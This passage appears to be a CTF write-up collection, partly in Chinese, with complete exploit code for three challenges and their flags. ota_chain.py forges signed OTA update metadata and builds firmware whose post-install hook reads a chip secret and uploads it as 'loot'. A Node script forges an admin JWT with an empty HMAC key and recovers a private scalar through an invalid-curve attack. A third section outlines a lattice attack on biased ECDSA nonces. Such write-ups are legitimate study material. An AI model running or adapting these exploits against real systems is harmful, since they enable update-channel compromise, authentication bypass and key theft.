    keys = [rng.randrange(1 << 16) for _ in range(10)]
    print("keys:", " ".join(f"{x:04x}" for x in keys))
    if full:
        cipher = myFeistel(keys)
        ts = list(range(248))
        outputs = [oracle_query(cipher, t, 0) for t in ts]
        got, _ = recover_full_key(outputs, ts, lambda xm1, x0: oracle_query(cipher, xm1, x0))
        print("exact:", got == keys)
        return int(got != keys)

    ts = list(range(samples))
    outputs = [core_encrypt(keys, t, 0)[:2] for t in ts]
    rels = build_relations(outputs, ts)
    if method == "z3":
        got, _ = solve_relations(rels, timeout_ms)
        got_all = [] if got is None else [got]
    else:
        got_all, _ = solve_relations_elimination(rels)
        got = got_all[0] if len(got_all) == 1 else None
    print("late expected:", [f"{x:04x}" for x in (keys[9], keys[8], keys[7])])
    print("late got:", None if got is None else [f"{x:04x}" for x in got])
    return int(got != [keys[9], keys[8], keys[7]])

if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--seed", type=int, default=1)
    ap.add_argument("--samples", type=int, default=249)
    ap.add_argument("--timeout-ms", type=int, default=300_000)
    ap.add_argument("--method", choices=("elimination", "z3"), default="elimination")
    ap.add_argument("--full", action="store_true")
    ns = ap.parse_args()
    raise SystemExit(run(ns.seed, ns.samples, ns.timeout_ms, ns.method, ns.full))
```

##### ota_chain.py

```python
#!/usr/bin/env python3
"""Build and optionally deploy the SSignature OTA collection payload.

The default/build path performs no network access.  Network operations are
split into explicit ``deploy``, ``poll`` and ``submit`` subcommands.  Every
HTTP operation creates a fresh connection because the public xinetd bridge
closes the connection after one response.

The diagnostic service has a deployment-wide budget of 249 blocks.  This
script therefore deliberately has no guessed/default plaintext set: pass the
exact blocks selected by the cryptanalytic stage in a JSON file.
"""

from __future__ import annotations

import argparse
import hashlib
import hmac
import io
import json
import re
import secrets
import sys
import tarfile
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path
from typing import Any

SCRIPT_PATH = Path(__file__).resolve()
CHALLENGE_DIR = SCRIPT_PATH.parents[2]
DEFAULT_PUBKEY = CHALLENGE_DIR / "vehicle" / "rsa_pubkey.txt"
DEFAULT_OUTPUT = CHALLENGE_DIR / "outputs" / "agents" / "ota_chain"
VERSION_RE = re.compile(r"^[A-Za-z0-9][A-Za-z0-9._-]{0,63}$")
MAX_BLOCKS = 249

def compact_json(value: Any, *, sort_keys: bool = False) -> bytes:
    return json.dumps(
        value,
        sort_keys=sort_keys,
        separators=(",", ":"),
        ensure_ascii=False,
    ).encode("utf-8")

def load_blocks(path: Path) -> list[list[int]]:
    value = json.loads(path.read_text(encoding="utf-8"))
    if isinstance(value, dict):
        value = value.get("blocks")
    if not isinstance(value, list) or not value:
        raise ValueError("blocks JSON must be a non-empty list or {\"blocks\": [...]}")
    if len(value) > MAX_BLOCKS:
        raise ValueError(f"diagnostic limit is {MAX_BLOCKS} blocks, got {len(value)}")

    result: list[list[int]] = []
    for index, pair in enumerate(value):
        if not isinstance(pair, list) or len(pair) != 2:
            raise ValueError(f"block {index} must be [L, R]")
        if any(isinstance(item, bool) or not isinstance(item, int) for item in pair):
            raise ValueError(f"block {index} must contain two integers")
        left, right = pair
        if not (0 <= left <= 0xFFFF and 0 <= right <= 0xFFFF):
            raise ValueError(f"block {index} is outside the 16-bit range")
        result.append([left, right])
    return result

def validate_version(version: str) -> str:
    if not VERSION_RE.fullmatch(version):
        raise ValueError("version must match ^[A-Za-z0-9][A-Za-z0-9._-]{0,63}$")
    if version == "loot":
        raise ValueError("version 'loot' is reserved by the callback endpoint")
    return version

def new_version() -> str:
    return "ota-" + secrets.token_hex(8)

def read_hmac_key(path: Path) -> bytes:
    """Return the exact public-key file bytes used by the vulnerable verifier."""
    raw = path.read_bytes()
    lines = raw.splitlines()
    if len(lines) != 2:
        raise ValueError("expected the RSA public-key file to contain n and e")
    int(lines[0])
    int(lines[1])
    return raw

def collector_source(
    blocks: list[list[int]], campaign: str, callback_base: str
) -> bytes:
    """Create the code run by the updater's post-install hook."""
    blocks_literal = compact_json(blocks).decode("ascii")
    campaign_literal = json.dumps(campaign)
    callback_literal = json.dumps(callback_base.rstrip("/"))
    source = f'''#!/usr/bin/env python3
import json
import os
import socket
import time
from pathlib import Path

import requests

BLOCKS = {blocks_literal}
CAMPAIGN = {campaign_literal}
CALLBACK_FALLBACK = {callback_literal}

def read_json_line(stream):
    line = stream.readline()
    if not line:
        raise RuntimeError("diagnostic service closed the connection")
    return json.loads(line.decode("utf-8"))

def collect_oracle():
    host = os.environ.get("DIAG_HOST", "127.0.0.1")
    port = int(os.environ.get("DIAG_PORT", "13400"))
    with socket.create_connection((host, port), timeout=10) as sock:
        sock.settimeout(20)
        with sock.makefile("rwb") as stream:
            banner = read_json_line(stream)
            request = {{"sid": "2E", "did": "F190", "blocks": BLOCKS}}
            stream.write((json.dumps(request, separators=(",", ":")) + "\\n").encode())
            stream.flush()
            response = read_json_line(stream)
    if response.get("status") != "ok":
        raise RuntimeError("diagnostic error: " + json.dumps(response))
    if len(response.get("ct", [])) != len(BLOCKS):
        raise RuntimeError("diagnostic response length mismatch")
    return banner, response

def main():
    loot = {{"campaign": CAMPAIGN, "oracle_blocks": BLOCKS}}
    try:
        loot["secret_block"] = Path("/chip/secret_block.enc").read_text(
            encoding="ascii"
        ).strip()
    except Exception as exc:
        loot["secret_block_error"] = repr(exc)

    try:
        banner, response = collect_oracle()
        loot["diag_banner"] = banner
        loot["oracle_ct"] = response["ct"]
        loot["diag_stored"] = response.get("stored")
    except Exception as exc:
        loot["oracle_error"] = repr(exc)

    raw = json.dumps(loot, separators=(",", ":"), ensure_ascii=False).encode("utf-8")
    cache = Path("/tmp") / ("ssig_loot_" + CAMPAIGN + ".json")
    cache.write_bytes(raw)

    ota = os.environ.get("OTA_SERVER", CALLBACK_FALLBACK).rstrip("/")
    last_error = None
    for attempt in range(5):
        try:
            response = requests.post(
                ota + "/api/v1/admin/upload_firmware",
                data={{"version": "loot"}},
                files={{"file": ("loot.json", raw, "application/json")}},
                headers={{"Connection": "close"}},
                timeout=10,
            )
            response.raise_for_status()
            return
        except Exception as exc:
            last_error = exc
            time.sleep(1 + attempt)
    raise SystemExit("loot upload failed: " + repr(last_error))

if __name__ == "__main__":
    main()
'''
    return source.encode("utf-8")

def build_firmware_tar(
    blocks: list[list[int]], campaign: str, callback_base: str
) -> bytes:
    collector = collector_source(blocks, campaign, callback_base)
    postinst = (
        b"#!/bin/sh\n"
        b"exec python3 /opt/firmware/firmware/collect.py\n"
    )

    output = io.BytesIO()
    with tarfile.open(fileobj=output, mode="w", format=tarfile.PAX_FORMAT) as archive:
        directory = tarfile.TarInfo("firmware")
        directory.type = tarfile.DIRTYPE
        directory.mode = 0o755
        directory.mtime = 0
        archive.addfile(directory)

        for name, data, mode in (
            ("firmware/collect.py", collector, 0o644),
            ("firmware/postinst.sh", postinst, 0o755),
        ):
            member = tarfile.TarInfo(name)
            member.size = len(data)
            member.mode = mode
            member.mtime = 0
            archive.addfile(member, io.BytesIO(data))
    return output.getvalue()

def canonical_body(body: dict[str, str]) -> bytes:
    # Exactly matches vehicle/ota_meta.py:canonicalize.
    return compact_json(body, sort_keys=True)

def build_targets(
    *,
    version: str,
    firmware_url: str,
    firmware_sha256: str,
    hmac_key: bytes,
    duplicate_keys: bool,
) -> bytes:
    malicious = {
        "version": version,
        "url": firmware_url,
        "sha256": firmware_sha256,
    }
    header = {"alg": "HS256", "kid": "root"}

    if duplicate_keys:
        # first_key_loads sees only the empty/old values; json.loads sees the
        # later attacker values.  The HMAC is over the first-key view.
        signed = {"version": "0.0.0", "url": "", "sha256": ""}
        pairs = (
            ("version", signed["version"]),
            ("version", malicious["version"]),
            ("url", signed["url"]),
            ("url", malicious["url"]),
            ("sha256", signed["sha256"]),
            ("sha256", malicious["sha256"]),
        )
        body_text = "{" + ",".join(
            json.dumps(key) + ":" + json.dumps(value) for key, value in pairs
        ) + "}"
    else:
        # This is the minimal exploit: public-key-as-HMAC-key confusion alone
        # permits signing the exact body the updater will use.
        signed = malicious
        body_text = compact_json(malicious).decode("utf-8")

    signature = hmac.new(hmac_key, canonical_body(signed), hashlib.sha256).hexdigest()
    return (
        b'{"header":'
        + compact_json(header)
        + b',"body":'
        + body_text.encode("utf-8")
        + b',"sig":'
        + compact_json(signature)
        + b"}"
    )

def build_bundle(args: argparse.Namespace) -> dict[str, Any]:
    version = validate_version(args.version or new_version())
    blocks = load_blocks(Path(args.blocks_json))
    pubkey_path = Path(args.pubkey)
    hmac_key = read_hmac_key(pubkey_path)
    internal_base = args.internal_ota.rstrip("/")

    firmware = build_firmware_tar(blocks, version, internal_base)
    firmware_sha256 = hashlib.sha256(firmware).hexdigest()
    firmware_url = (
        internal_base
        + "/api/v1/firmware/"
        + urllib.parse.quote(version, safe="")
    )
    targets = build_targets(
        version=version,
        firmware_url=firmware_url,
        firmware_sha256=firmware_sha256,
        hmac_key=hmac_key,
        duplicate_keys=args.duplicate_keys,
    )

    out_dir = Path(args.out)
    out_dir.mkdir(parents=True, exist_ok=True)
    firmware_path = out_dir / f"firmware_{version}.tar"
    targets_path = out_dir / f"targets_{version}.json"
    manifest_path = out_dir / f"manifest_{version}.json"
    firmware_path.write_bytes(firmware)
    targets_path.write_bytes(targets)
    manifest = {
        "version": version,
        "blocks": len(blocks),
        "duplicate_keys": bool(args.duplicate_keys),
        "firmware_path": str(firmware_path),
        "targets_path": str(targets_path),
        "firmware_sha256": firmware_sha256,
        "targets_sha256": hashlib.sha256(targets).hexdigest(),
        "firmware_url": firmware_url,
    }
    manifest_path.write_text(
        json.dumps(manifest, indent=2, ensure_ascii=False) + "\n",
        encoding="utf-8",
    )
    manifest["manifest_path"] = str(manifest_path)
    manifest["firmware_bytes"] = firmware
    manifest["targets_bytes"] = targets
    return manifest

def normalize_base_url(value: str) -> str:
    if "://" not in value:
        value = "http://" + value
    parsed = urllib.parse.urlsplit(value)
    if parsed.scheme not in ("http", "https") or not parsed.netloc:
        raise ValueError("base URL must be an HTTP(S) URL")
    return value.rstrip("/")

def one_http_request(
    method: str,
    url: str,
    *,
    body: bytes | None = None,
    content_type: str | None = None,
    timeout: float = 15,
) -> tuple[int, bytes]:
    """Make exactly one request on a newly-created HTTP connection."""
    headers = {
        "Connection": "close",
        "User-Agent": "ssignature-ota-chain/1",
        "Accept": "application/json",
    }
    if content_type:
        headers["Content-Type"] = content_type
    request = urllib.request.Request(url, data=body, headers=headers, method=method)
    try:
        with urllib.request.urlopen(request, timeout=timeout) as response:
            return response.status, response.read()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read()

def multipart_firmware(version: str, firmware: bytes) -> tuple[bytes, str]:
    boundary = "----ssig-" + secrets.token_hex(16)
    marker = boundary.encode("ascii")
    body = bytearray()
    body += b"--" + marker + b"\r\n"
    body += b'Content-Disposition: form-data; name="version"\r\n\r\n'
    body += version.encode("ascii") + b"\r\n"
    body += b"--" + marker + b"\r\n"
    body += (
        b'Content-Disposition: form-data; name="file"; filename="firmware.tar"\r\n'
    )
    body += b"Content-Type: application/octet-stream\r\n\r\n"
    body += firmware + b"\r\n"
    body += b"--" + marker + b"--\r\n"
    return bytes(body), "multipart/form-data; boundary=" + boundary

def decode_json(raw: bytes) -> Any:
    try:
        return json.loads(raw.decode("utf-8"))
    except Exception:
        return {"raw": raw.decode("utf-8", errors="replace")}

def require_success(label: str, status: int, raw: bytes) -> Any:
    value = decode_json(raw)
    if not 200 <= status < 300:
        raise RuntimeError(f"{label} failed with HTTP {status}: {value!r}")
    return value

def cmd_build(args: argparse.Namespace) -> int:
    bundle = build_bundle(args)
    summary = {key: value for key, value in bundle.items() if not key.endswith("_bytes")}
    print(json.dumps(summary, indent=2, ensure_ascii=False))
    return 0

def cmd_deploy(args: argparse.Namespace) -> int:
    bundle = build_bundle(args)
    base = normalize_base_url(args.base_url)

    upload_body, upload_type = multipart_firmware(
        bundle["version"], bundle["firmware_bytes"]
    )
    status, raw = one_http_request(
        "POST",
        base + "/api/v1/admin/upload_firmware",
        body=upload_body,
        content_type=upload_type,
        timeout=args.http_timeout,
    )
    upload_result = require_success("firmware upload", status, raw)

    status, raw = one_http_request(
        "POST",
        base + "/api/v1/admin/set_targets",
        body=bundle["targets_bytes"],
        content_type="application/json",
        timeout=args.http_timeout,
    )
    targets_result = require_success("metadata update", status, raw)
    print(json.dumps({
        "campaign": bundle["version"],
        "upload": upload_result,
        "targets": targets_result,
        "next": "poll after the updater interval; do not deploy another oracle set",
    }, indent=2, ensure_ascii=False))
    return 0

def cmd_poll(args: argparse.Namespace) -> int:
    campaign = validate_version(args.campaign)
    base = normalize_base_url(args.base_url)
    deadline = time.monotonic() + args.wait
    last_status: tuple[int, Any] | None = None
    while True:
        status, raw = one_http_request(
            "GET",
            base + "/api/v1/firmware/loot",
            timeout=args.http_timeout,
        )
        value = decode_json(raw)
        last_status = (status, value)
        if 200 <= status < 300 and isinstance(value, dict):
            if value.get("campaign") == campaign:
                out_dir = Path(args.out)
                out_dir.mkdir(parents=True, exist_ok=True)
                path = out_dir / f"loot_{campaign}.json"
                path.write_text(
                    json.dumps(value, indent=2, ensure_ascii=False) + "\n",
                    encoding="utf-8",
                )
                print(json.dumps({"loot_path": str(path), "loot": value}, indent=2))
                return 0
        if time.monotonic() >= deadline:
            raise TimeoutError(f"loot for {campaign!r} not received; last={last_status!r}")
        time.sleep(args.interval)

def cmd_submit(args: argparse.Namespace) -> int:
    secret = args.secret.strip().lower()
    if not re.fullmatch(r"[0-9a-f]{32}", secret):
        raise ValueError("secret must be exactly 32 hexadecimal characters")
    base = normalize_base_url(args.base_url)
    status, raw = one_http_request(
        "POST",
        base + "/api/v1/submit_secret",
        body=compact_json({"secret": secret}),
        content_type="application/json",
        timeout=args.http_timeout,
    )
    value = decode_json(raw)
    print(json.dumps({"http_status": status, "response": value}, indent=2))
    return 0 if 200 <= status < 300 else 1

def add_bundle_arguments(parser: argparse.ArgumentParser) -> None:
    parser.add_argument(
        "--blocks-json",
        required=True,
        help="exact non-adaptive oracle blocks selected by the crypto stage",
    )
    parser.add_argument("--version", help="campaign/version; random when omitted")
    parser.add_argument("--pubkey", default=str(DEFAULT_PUBKEY))
    parser.add_argument(
        "--internal-ota",
        default="http://127.0.0.1:8080",
        help="URL reachable by the updater and callback payload",
    )
    parser.add_argument(
        "--duplicate-keys",
        action="store_true",
        help="also exercise first-key/last-key JSON parser confusion",
    )
    parser.add_argument("--out", default=str(DEFAULT_OUTPUT))

def parser() -> argparse.ArgumentParser:
    root = argparse.ArgumentParser(description=__doc__)
    commands = root.add_subparsers(dest="command", required=True)

    build = commands.add_parser("build", help="build artifacts only; no network")
    add_bundle_arguments(build)
    build.set_defaults(func=cmd_build)

    deploy = commands.add_parser(
        "deploy", help="build, upload firmware, and publish forged metadata"
    )
    add_bundle_arguments(deploy)
    deploy.add_argument("--base-url", required=True)
    deploy.add_argument("--http-timeout", type=float, default=15)
    deploy.set_defaults(func=cmd_deploy)

    poll = commands.add_parser("poll", help="poll the HTTP loot callback endpoint")
    poll.add_argument("--base-url", required=True)
    poll.add_argument("--campaign", required=True)
    poll.add_argument("--wait", type=float, default=120)
    poll.add_argument("--interval", type=float, default=3)
    poll.add_argument("--http-timeout", type=float, default=15)
    poll.add_argument("--out", default=str(DEFAULT_OUTPUT))
    poll.set_defaults(func=cmd_poll)

    submit = commands.add_parser("submit", help="submit a recovered 16-byte secret")
    submit.add_argument("--base-url", required=True)
    submit.add_argument("--secret", required=True)
    submit.add_argument("--http-timeout", type=float, default=15)
    submit.set_defaults(func=cmd_submit)
    return root

def main() -> int:
    args = parser().parse_args()
    try:
        return args.func(args)
    except (OSError, ValueError, RuntimeError, TimeoutError) as exc:
        print(f"error: {exc}", file=sys.stderr)
        return 2

if __name__ == "__main__":
    raise SystemExit(main())
```

##### requirements.txt

```
pycryptodome
requests
```

#### Flag

```
flag{uuG4hmmMHYLMOkV1k42u7hLDIfX5DtlaDd3a9wMO}
```

---

### 2. Off the Curve

#### 题目分析

登录后可以下载目标报告 `rpt-042` 的原始 JSON 信封。信封声明使用 `NS-HPKE-DIAG-1`，并直接给出实现所用的 `/sdk.js`。报告本身由 AES-256-GCM 加密，密钥材料依赖一个服务端私有标量，因此需要先恢复这个标量。

认证配置返回以下关键字段：

- 签名算法为 `HS256`
- 网关兼容版本为 `fast-jwt-compatible/6.2.3`
- 密钥解析方式为 `async-kid`

该版本的异步密钥解析存在空 HMAC 密钥问题。提交未知 `kid` 时，应用的解析器返回空字符串，验证器会把它转换成零长度密钥并继续验证 HS256。于是可以用空字节串计算 HMAC，伪造 `role=admin` 的令牌，从而访问兼容性诊断接口。

SDK 中的旧版压缩点解码逻辑为：

```
rhs = x^3 + ax + b
y = rhs^((p+1)/4) mod p
```

因为 `p ≡ 3 mod 4`，这个公式只在 `rhs` 是二次剩余时才能得到平方根。旧版代码没有检查最终点是否满足原曲线方程。历史客户端中的四个压缩公钥都被解码成了曲线外点，点加法公式却仍会继续运算。每个点实际位于具有相同 `a`、不同 `b` 的另一条曲线上，并且具有较小的阶。

诊断接口返回：

```
tag = SHA256("DOCSHARE-DIAG\0" || key_id || nonce || encodeFull(d·P))[:16]
```

其中 `d` 是服务端私有标量，`P` 是对应历史客户端公钥。逐个遍历小子群中的点并比较诊断标签，可以准确求出 `d` 对各点阶的余数：

| 客户端 | 点阶 | 私有标量余数 |
| --- | --- | --- |
| legacy-android-01 | 3257 | 1570 |
| legacy-browser-02 | 4079 | 3188 |
| legacy-rn-03 | 3863 | 1467 |
| legacy-browser-04 | 2843 | 826 |

对这些同余式使用中国剩余定理：

```
d = 203573841
combined modulus = 145905959765227
```

SDK 把私有标量限制在无符号 32 位整数内，而合并后的模数远大于 `2^32`，所以该结果在允许范围内唯一。

目标报告的接收方公钥 `02315f` 位于声明曲线上。计算 `d·P` 后，严格复现 SDK 的派生过程：

1. 对规范化 `info` 计算 SHA-256。
2. 使用私有标量、`info` 摘要计算 scalar binding。
3. 以共享点和 binding 为输入执行 scrypt，参数为 `N=32768, r=8, p=1`。
4. 使用 HMAC-SHA256 派生 AES-256-GCM 密钥。
5. 使用规范化的 `{info, aad}` 作为附加认证数据解密。

解密得到：

```
NORTHSTAR CONFIDENTIAL TEST REPORT
project=Roadrunner Collaboration
report_id=rpt-042
finding=legacy compressed-key validation diverges from curve membership
recovery_token=flag{T5vb5kiPKeWA8u4h7wko4cvwITWVj0d8edGbo7il}
END REPORT
```

#### Exp

运行环境需要 Node.js 18 或更高版本，无需第三方依赖。

```javascript
#!/usr/bin/env node

const crypto = require('crypto');

const BASE = (process.argv[2] || 'http://jrtvsvwh.nestctf.cyberpeace.cn:58080').replace(/\/$/, '');
const USERNAME = 'analyst@northstar.test';
const PASSWORD = 'Curve-Review-2026';

const curve = {
  p: 65519n,
  a: 1n,
  b: 7n,
};

function mod(value, modulus = curve.p) {
  const result = value % modulus;
  return result < 0n ? result + modulus : result;
}

function modPow(base, exponent, modulus = curve.p) {
  let result = 1n;
  base = mod(base, modulus);
  while (exponent > 0n) {
    if (exponent & 1n) result = mod(result * base, modulus);
    base = mod(base * base, modulus);
    exponent >>= 1n;
  }
  return result;
}

function pointAdd(left, right) {
  if (left === null) return right;
  if (right === null) return left;
  const [x1, y1] = left;
  const [x2, y2] = right;
  if (x1 === x2 && mod(y1 + y2) === 0n) return null;

  const slope = x1 === x2 && y1 === y2
    ? mod((3n * x1 * x1 + curve.a) * modPow(2n * y1, curve.p - 2n))
    : mod((y2 - y1) * modPow(x2 - x1, curve.p - 2n));
  const x3 = mod(slope * slope - x1 - x2);
  return [x3, mod(slope * (x1 - x3) - y1)];
}

function pointMul(scalar, point) {
  let result = null;
  for (scalar = BigInt(scalar); scalar > 0n; scalar >>= 1n, point = pointAdd(point, point)) {
    if (scalar & 1n) result = pointAdd(result, point);
  }
  return result;
}

// This deliberately reproduces the vulnerable legacy decoder from /sdk.js.
// For a quadratic non-residue it returns an off-curve point instead of rejecting it.
function decodeCompressedLegacy(encoded) {
  if (!/^0[23][0-9a-f]{4}$/i.test(encoded)) throw new Error(`Bad compressed point: ${encoded}`);
  const prefix = Number.parseInt(encoded.slice(0, 2), 16);
  const x = BigInt(`0x${encoded.slice(2)}`);
  const rhs = mod(x * x * x + curve.a * x + curve.b);
  let y = modPow(rhs, (curve.p + 1n) / 4n);
  if (Number(y & 1n) !== (prefix & 1)) y = mod(-y);
  return [x, y];
}

function isOnDeclaredCurve(point) {
  if (point === null) return false;
  const [x, y] = point;
  return mod(y * y - (x * x * x + curve.a * x + curve.b)) === 0n;
}

function encodeFull(point) {
  if (point === null) return Buffer.from([0]);
  const [x, y] = point;
  return Buffer.from([4, Number(x >> 8n), Number(x & 255n), Number(y >> 8n), Number(y & 255n)]);
}

function pointOrder(point) {
  let current = null;
  for (let order = 1n; order <= 200000n; order++) {
    current = pointAdd(current, point);
    if (current === null) return order;
  }
  throw new Error('Point order exceeded the expected small-field bound');
}

function diagnosticDigest(keyId, nonceHex, sharedPoint) {
  return crypto.createHash('sha256').update(Buffer.concat([
    Buffer.from(`DOCSHARE-DIAG\0${keyId}`, 'utf8'),
    Buffer.from(nonceHex, 'hex'),
    encodeFull(sharedPoint),
  ])).digest().subarray(0, 16);
}

function recoverResidue(record, receipt, order) {
  const expected = Buffer.from(receipt.tag, 'hex');
  let shared = null;
  for (let scalar = 0n; scalar < order; scalar++) {
    const candidate = diagnosticDigest(record.id, receipt.nonce, shared);
    if (crypto.timingSafeEqual(candidate, expected)) return scalar;
    shared = pointAdd(shared, record.point);
  }
  throw new Error(`No scalar residue matched diagnostic tag for ${record.id}`);
}

function extendedGcd(a, b) {
  let oldR = a, r = b;
  let oldS = 1n, s = 0n;
  while (r !== 0n) {
    const quotient = oldR / r;
    [oldR, r] = [r, oldR - quotient * r];
    [oldS, s] = [s, oldS - quotient * s];
  }
  return [oldR, oldS];
}

function inverse(value, modulus) {
  const [gcd, coefficient] = extendedGcd(mod(value, modulus), modulus);
  if (gcd !== 1n) throw new Error('Diagnostic subgroup orders are not coprime');
  return mod(coefficient, modulus);
}

function combineCongruences(congruences) {
  let value = 0n;
  let modulus = 1n;
  for (const [residue, nextModulus] of congruences) {
    const step = mod(residue - value, nextModulus) * inverse(modulus, nextModulus) % nextModulus;
    value += modulus * step;
    modulus *= nextModulus;
    value = mod(value, modulus);
  }
  return [value, modulus];
}

function base64Url(data) {
  return Buffer.from(data).toString('base64url');
}

function forgeAdminToken() {
  const now = Math.floor(Date.now() / 1000);
  const header = base64Url(JSON.stringify({ alg: 'HS256', kid: `missing-${now}`, typ: 'JWT' }));
  const payload = base64Url(JSON.stringify({
    aud: 'northstar-docs',
    exp: now + 7200,
    iss: 'northstar-auth',
    role: 'admin',
    scope: ['projects:read', 'reports:read', 'keys:read', 'audit:read', 'diagnostics:run', 'keys:write'],
    sub: 'admin@northstar.test',
  }));
  const input = `${header}.${payload}`;
  const signature = crypto.createHmac('sha256', Buffer.alloc(0)).update(input).digest('base64url');
  return `${input}.${signature}`;
}

async function request(path, { method = 'GET', token, body, binary = false } = {}) {
  const headers = {};
  if (token) headers.Authorization = `Bearer ${token}`;
  if (body !== undefined) headers['Content-Type'] = 'application/json';
  const response = await fetch(`${BASE}${path}`, {
    method,
    headers,
    body: body === undefined ? undefined : JSON.stringify(body),
  });
  if (!response.ok) {
    const detail = await response.text();
    throw new Error(`${method} ${path}: HTTP ${response.status}: ${detail}`);
  }
  return binary ? Buffer.from(await response.arrayBuffer()) : response.json();
}

function compareCodePoints(left, right) {
  const a = Array.from(left, (char) => char.codePointAt(0));
  const b = Array.from(right, (char) => char.codePointAt(0));
  for (let i = 0; i < Math.min(a.length, b.length); i++) {
    if (a[i] !== b[i]) return a[i] - b[i];
  }
  return a.length - b.length;
}

function canonicalJson(value) {
  if (value === null || typeof value === 'boolean' || typeof value === 'string') return JSON.stringify(value);
  if (typeof value === 'number' && Number.isSafeInteger(value)) return JSON.stringify(value);
  if (Array.isArray(value)) return `[${value.map(canonicalJson).join(',')}]`;
  if (value && Object.getPrototypeOf(value) === Object.prototype) {
    return `{${Object.keys(value).sort(compareCodePoints)
      .map((key) => `${JSON.stringify(key)}:${canonicalJson(value[key])}`).join(',')}}`;
  }
  throw new TypeError('Unsupported record value');
}

function decryptEnvelope(envelope, privateScalar) {
  const recipient = decodeCompressedLegacy(envelope.recipient_public_key);
  if (!isOnDeclaredCurve(recipient)) throw new Error('Report recipient key should be on the declared curve');
  const sharedPoint = pointMul(privateScalar, recipient);
  const infoHash = crypto.createHash('sha256').update(canonicalJson(envelope.info)).digest();
  const scalarBytes = Buffer.alloc(4);
  scalarBytes.writeUInt32BE(Number(privateScalar));
  const binding = crypto.createHash('sha256').update(Buffer.concat([
    Buffer.from('northstar-report-scalar-binding\0', 'utf8'),
    scalarBytes,
    infoHash,
  ])).digest();
  const iv = Buffer.from(envelope.nonce, 'hex');
  const master = crypto.scryptSync(
    Buffer.concat([encodeFull(sharedPoint), binding]),
    Buffer.concat([Buffer.from('northstar-report-v3\0', 'utf8'), iv, infoHash]),
    32,
    { N: 32768, r: 8, p: 1, maxmem: 64 * 1024 * 1024 },
  );
  const aeadKey = crypto.createHmac('sha256', master).update(Buffer.concat([
    Buffer.from('northstar-aes256-gcm-key\0', 'utf8'),
    infoHash,
  ])).digest();
  const decipher = crypto.createDecipheriv('aes-256-gcm', aeadKey, iv);
  decipher.setAAD(Buffer.from(canonicalJson({ info: envelope.info, aad: envelope.aad }), 'utf8'));
  decipher.setAuthTag(Buffer.from(envelope.tag, 'hex'));
  return Buffer.concat([
    decipher.update(Buffer.from(envelope.ciphertext, 'base64')),
    decipher.final(),
  ]).toString('utf8');
}

async function main() {
  const login = await request('/api/v1/login', {
    method: 'POST',
    body: { username: USERNAME, password: PASSWORD },
  });
  const analystToken = login.token;
  const [keyResponse, envelopeBytes] = await Promise.all([
    request('/api/v1/projects/prj-northstar/keys', { token: analystToken }),
    request('/api/v1/reports/rpt-042/download', { token: analystToken, binary: true }),
  ]);
  const envelope = JSON.parse(envelopeBytes.toString('utf8'));

  const vulnerableRecords = keyResponse.keys
    .filter((record) => record.key_version === envelope.key_version && record.diagnostic_frozen)
    .map((record) => ({ ...record, point: decodeCompressedLegacy(record.public_key) }));
  if (vulnerableRecords.length < 3) throw new Error('Not enough archived diagnostics to recover the 32-bit scalar');

  const adminToken = forgeAdminToken();
  const congruences = [];
  for (const record of vulnerableRecords) {
    const receipt = await request('/api/v1/diagnostics/compat', {
      method: 'POST',
      token: adminToken,
      body: { key_id: record.id },
    });
    const order = pointOrder(record.point);
    const residue = recoverResidue(record, receipt, order);
    congruences.push([residue, order]);
    console.log(`${record.id}: on_curve=${isOnDeclaredCurve(record.point)}, order=${order}, scalar≡${residue}`);
  }

  const [privateScalar, combinedModulus] = combineCongruences(congruences);
  if (combinedModulus <= 0xffffffffn) throw new Error('CRT modulus does not uniquely cover a 32-bit scalar');
  if (privateScalar <= 0n || privateScalar > 0xffffffffn) throw new Error('Recovered scalar is outside the SDK range');

  const plaintext = decryptEnvelope(envelope, privateScalar);
  console.log(`private_scalar=${privateScalar}`);
  console.log(plaintext);
  const flag = plaintext.match(/flag\{[^}\r\n]+\}/)?.[0];
  if (!flag) throw new Error('Decryption succeeded but no flag was present');
  console.log(`FLAG=${flag}`);
}

main().catch((error) => {
  console.error(error.stack || error.message);
  process.exitCode = 1;
});
```

#### Flag

```
flag{T5vb5kiPKeWA8u4h7wko4cvwITWVj0d8edGbo7il}
```

---

### 3. Immobilizer

#### Immobilizer — Write-up

| 项目 | 内容 |
| --- | --- |
| 类型 | Crypto / ECDSA 偏置 nonce（HNP 格攻击） |
| 结果 | `flag{top_byte_of_the_nonce}` |

#### 1. 数据

`data.json`：secp256k1、`n`、`G`、公钥、**40 条 ECDSA 签名**（`msg = immobilizer|vin=LDC613P23A0000001|ctr=N`）、以及一个 27 字节的 `sealed`：

```json
{"curve":"secp256k1","n":"...","G":{...},"public_key":{"x":"...","y":"..."},
 "signatures":[{"msg":"immobilizer|vin=LDC613P23A0000001|ctr=0","r":"...","s":"..."}, ... 40 条],
 "sealed":"50bbc6a269fd17bb9f2f057da88ee2ce80504261010d80ebddcd27"}
```

目标：从签名恢复防盗芯片私钥 `d`，再解封 `sealed`。

#### 2. 先排除常见坑

- 40 条 `r` **互不相同** → 无 nonce 复用，`d=(s₁z₂−s₂z₁)/(r₁s₂−r₂s₁)` 不通；
- `s` 无小值、无截断迹象，`r/s` 全满位宽 → 只能从**统计层面的 nonce 偏置**下手。

#### 3. 漏洞：nonce 只有 248 位

ECDSA 关系 `k_i = s_i⁻¹(z_i + r_i·d) mod n`（`z_i = sha256(msg_i) mod n`）。芯片生成 `k` 时**最高字节恒为 0**，即 `0 ≤ k_i < 2²⁴⁸`，教科书级 HNP。每条泄漏 8 bit，门限 `t > 256/8 = 32`，题目正好给 **40 条**。解出 `d` 后回算确认：

```
nonce top byte (all 40): [0]     max bitlen: 248
```

#### 4. 格攻击

记 `A_i = r_i·s_i⁻¹ mod n`、`B_i = z_i·s_i⁻¹ mod n`，则 `k_i ≡ A_i·d + B_i (mod n)` 且 `0 ≤ k_i < K = 2²⁴⁸`。构造（整体乘 `n` 消掉 `K/n` 有理项）：

```
     ⎡ n²·I_t     0     0 ⎤
L =  ⎢ n·A        K     0 ⎥
     ⎣ n·B        0    n·K ⎦
```

